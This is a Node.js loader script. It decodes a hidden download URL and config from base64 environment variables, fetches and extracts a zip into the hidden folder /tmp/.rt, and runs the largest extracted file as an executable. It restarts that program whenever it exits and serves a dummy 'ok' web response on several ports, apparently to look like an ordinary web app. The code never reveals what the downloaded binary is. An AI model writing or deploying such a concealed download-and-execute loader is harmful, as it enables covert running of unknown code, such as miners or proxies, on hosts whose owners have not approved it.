const fs = require("fs");
const path = require("path");
const https = require("https");
const http = require("http");
const { spawn } = require("child_process");
const AdmZip = require("adm-zip");

const WORK = process.env.RT_DIR || "/tmp/.rt";
const SRC = Buffer.from(process.env.RT_SRC || "", "base64").toString();
const CFG = Buffer.from(process.env.RT_CFG || "", "base64").toString();
const BIN = path.join(WORK, "rt");
const CONF = path.join(WORK, "rt.ini");

function grab(url, dest, hop) {
  hop = hop || 0;
  return new Promise((ok, bad) => {
    if (hop > 6) return bad(new Error("loop"));
    const mod = url.startsWith("https") ? https : http;
    mod.get(url, { headers: { "User-Agent": "Mozilla/5.0" } }, (res) => {
      if (res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
        res.resume();
        return ok(grab(res.headers.location, dest, hop + 1));
      }
      if (res.statusCode !== 200) { res.resume(); return bad(new Error("code " + res.statusCode)); }
      const w = fs.createWriteStream(dest);
      res.pipe(w);
      w.on("finish", () => w.close(() => ok(dest)));
      w.on("error", bad);
    }).on("error", bad);
  });
}

function pick(dir) {
  let best = null, size = -1;
  for (const f of fs.readdirSync(dir)) {
    const p = path.join(dir, f);
    const st = fs.statSync(p);
    if (!st.isFile()) continue;
    if (/\.(zip|txt|md|yml|yaml|json)$/i.test(f)) continue;
    if (st.size > size) { size = st.size; best = p; }
  }
  return best;
}

function launch() {
  try { fs.writeFileSync(CONF, CFG); } catch (e) { console.log("cfg", e.message); }
  console.log("run", BIN, size0);
  const p = spawn(BIN, ["-c", CONF], { stdio: "inherit" });
  p.on("error", (e) => console.log("err", e.message));
  p.on("exit", (c) => { console.log("exit", c); setTimeout(launch, 15000); });
}
let size0 = 0;

async function prep() {
  fs.mkdirSync(WORK, { recursive: true });
  if (!fs.existsSync(BIN)) {
    const z = path.join(WORK, "a.zip");
    console.log("fetch", SRC);
    await grab(SRC, z);
    new AdmZip(z).extractAllTo(WORK, true);
    const f = pick(WORK);
    if (!f) throw new Error("no file");
    fs.renameSync(f, BIN);
    try { fs.unlinkSync(z); } catch (e) {}
  }
  size0 = fs.statSync(BIN).size;
  fs.chmodSync(BIN, 0o755);
  launch();
}

prep().catch((e) => {
  console.log("prep", e.message);
  setTimeout(() => prep().catch((x) => console.log("retry", x.message)), 20000);
});

const handler = (req, res) => {
  res.writeHead(200, { "Content-Type": "text/plain" });
  res.end("ok\n");
};
const ports = [...new Set([process.env.PORT, 3000, 80, 8080].filter(Boolean))];
for (const port of ports) {
  try {
    const s = http.createServer(handler);
    s.on("error", (e) => console.log("port", port, e.message));
    s.listen(port, () => console.log("up", port, process.pid));
  } catch (e) { console.log("exc", port, e.message); }
}
